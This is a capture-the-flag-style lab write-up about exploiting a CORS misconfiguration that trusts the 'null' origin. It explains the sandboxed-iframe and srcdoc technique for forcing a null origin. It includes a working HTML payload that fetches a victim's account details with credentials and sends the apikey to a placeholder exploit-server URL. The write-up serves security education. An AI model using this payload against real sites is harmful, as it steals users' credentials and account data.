# Lab 2 — CORS: CORS vulnerability with trusted null origin

**Level:** Apprentice | **Status:** Solved

## The vulnerability

Same bug family as Lab 1 — a too-permissive CORS allow-list — but this server specifically trusts the literal string `null` as a valid origin.

Confirmed in Burp Repeater: sent `GET /accountDetails` with `Origin: null`. The response came back with:

```
Access-Control-Allow-Origin: null
Access-Control-Allow-Credentials: true
```

## The exploit challenge

A normal page — even one hosted on the exploit server — has a real origin (its own domain), not `null`. So the delivery page itself has to be forced into genuinely sending `Origin: null` when it makes the request.

**The trick**: an `<iframe>` carrying the `sandbox` attribute **without** `allow-same-origin` in its value causes whatever loads inside it to run with origin `null` — it's one of the sandbox's built-in restrictions.

Paired with that: the `srcdoc` attribute, which lets you write a full inline HTML document directly as a string, instead of pointing `src` at a separate hosted page (which would just load normally, with the exploit server's own real origin — defeating the whole point).

## Payload

Reused the exact same fetch-chain script from [Lab 1](./lab-01.md) verbatim, just nested inside the sandboxed iframe's `srcdoc`:

```html
<iframe sandbox="allow-scripts" srcdoc="<script>
fetch('https://YOUR-LAB-ID.web-security-academy.net/accountDetails', {credentials: 'include'})
    .then(r => r.json())
    .then(j => fetch('https://YOUR-EXPLOIT-ID.exploit-server.net/log/' + j.apikey))
    .catch(e => fetch('https://YOUR-EXPLOIT-ID.exploit-server.net/log/error-' + e.message))
</script>"></iframe>
```

One detail that matters: the inner script's own quotes had to be switched to single quotes, since the whole script is now sitting inside the `srcdoc` attribute's double-quoted string — using double quotes inside would terminate the attribute early and break the markup.

## Mistake corrected along the way

First attempt kept the *conceptual explanation* of the technique as literal code (an unfilled placeholder iframe tag) instead of substituting the real script into `srcdoc`, and separately dropped the first `fetch('.../accountDetails', ...)` call entirely — pasting only the trailing `.then`/`.catch` chain. A recurring mistake pattern: when merging two known pieces (a technique you've just learned + a payload you already have from an earlier lab), it's easy to half-copy one or the other instead of actually combining them into one working whole.

## General lesson

A sandboxed iframe with no `allow-same-origin` is the standard way to make a request genuinely originate as `null` — useful whenever any origin-based check (CORS or otherwise) specifically trusts that literal value. `srcdoc` is the companion trick for getting arbitrary inline script to run inside that sandboxed context, without needing a second hosted page that would carry its own (non-null) real origin.

---

[← Lab 1](./lab-01.md) · [All CORS labs](./README.md) · [Lab 3 →](./lab-03.md)
